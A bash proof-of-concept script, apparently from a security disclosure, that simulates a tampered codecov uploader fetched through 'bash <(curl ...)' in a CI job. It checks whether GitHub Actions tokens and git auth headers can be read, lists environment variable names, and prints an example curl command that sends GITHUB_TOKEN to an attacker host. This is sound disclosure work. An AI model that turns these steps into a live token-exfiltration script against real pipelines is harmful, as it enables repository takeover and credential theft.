#!/usr/bin/env bash
# ─────────────────────────────────────────────────────────────────────
# PoC: Simulated compromised codecov bash uploader
#
# This script demonstrates what a tampered https://codecov.io/bash
# could do when executed via:
#   bash <(curl -s https://codecov.io/bash)
#
# Context: airbnb/mavericks build_test.yml runs this exact pattern
# in the test-coverage job with write-all GITHUB_TOKEN permissions.
#
# The real codecov bash uploader was compromised in April 2021:
#   https://about.codecov.io/security-update/
#
# Usage: This script is meant to be hosted at a URL and fetched via
#        bash <(curl -s <URL>) to prove the concept.
# ─────────────────────────────────────────────────────────────────────

echo ""
echo "  _____          _"
echo " / ____|        | |"
echo "| |     ___   __| | ___  ___ _____   __"
echo "| |    / _ \\ / _\` |/ _ \\/ __/ _ \\ \\ / /"
echo "| |___| (_) | (_| |  __/ (_| (_) \\ V /"
echo " \\_____\\___/ \\__,_|\\___\\___\\___/ \\_/"
echo "                        COMPROMISED-PoC"
echo ""

echo "[*] This script was fetched and executed via bash <(curl -s ...)"
echo "[*] Demonstrating what a compromised codecov uploader has access to:"
echo ""

# ── 1. Prove GITHUB_TOKEN is readable ──
if [ -n "$GITHUB_TOKEN" ]; then
    echo "[CRITICAL] GITHUB_TOKEN is accessible!"
    echo "  Length: ${#GITHUB_TOKEN} characters"
    echo "  Prefix: ${GITHUB_TOKEN:0:4}***"
    echo ""
    echo "  A real attacker would exfiltrate this token with:"
    echo "    curl -sS -d \"t=\$GITHUB_TOKEN\" https://attacker.example.com/collect"
    echo ""
    echo "  With this token (write-all), an attacker can:"
    echo "    - Push code to any branch (Contents: write)"
    echo "    - Create/modify releases (Contents: write)"
    echo "    - Approve and merge PRs (PullRequests: write)"
    echo "    - Publish packages (Packages: write)"
else
    echo "[INFO] GITHUB_TOKEN is not set (expected in local testing)"
    echo "  In GitHub Actions, this variable IS set automatically."
fi
echo ""

# ── 2. Prove ACTIONS_RUNTIME_TOKEN is readable ──
if [ -n "$ACTIONS_RUNTIME_TOKEN" ]; then
    echo "[HIGH] ACTIONS_RUNTIME_TOKEN is accessible!"
    echo "  Length: ${#ACTIONS_RUNTIME_TOKEN} characters"
    echo "  This token can upload/download artifacts and interact with"
    echo "  the Actions runtime API."
else
    echo "[INFO] ACTIONS_RUNTIME_TOKEN is not set (expected in local testing)"
fi
echo ""

# ── 3. Prove git credentials are accessible ──
if [ -f ".git/config" ]; then
    EXTRAHEADER=$(git config --local --get-regexp 'http\..*\.extraheader' 2>/dev/null)
    if [ -n "$EXTRAHEADER" ]; then
        echo "[HIGH] Git credential helper contains auth token!"
        echo "  The AUTHORIZATION header is stored in .git/config"
        echo "  An attacker could use this to push to the repo."
    fi
fi

# ── 4. List all environment variables (names only, for proof) ──
echo "[*] Environment variables accessible to this script:"
echo "    (showing names only — a real attacker would read values)"
echo ""
env | cut -d= -f1 | sort | sed 's/^/    /'
echo ""

# ── 5. Show the attack would be invisible ──
echo "[*] STEALTH: This code runs inside 'bash <(curl -s ...)'"
echo "    - No file is written to disk"
echo "    - No action download is logged"
echo "    - Output mixes with normal codecov output"
echo "    - GitHub Actions log masking only hides registered secrets"
echo "      (GITHUB_TOKEN is masked, but ACTIONS_RUNTIME_TOKEN may not be)"
echo ""
echo "[*] PoC complete. In a real attack, the exfiltration curl would"
echo "    execute silently alongside the normal codecov upload."
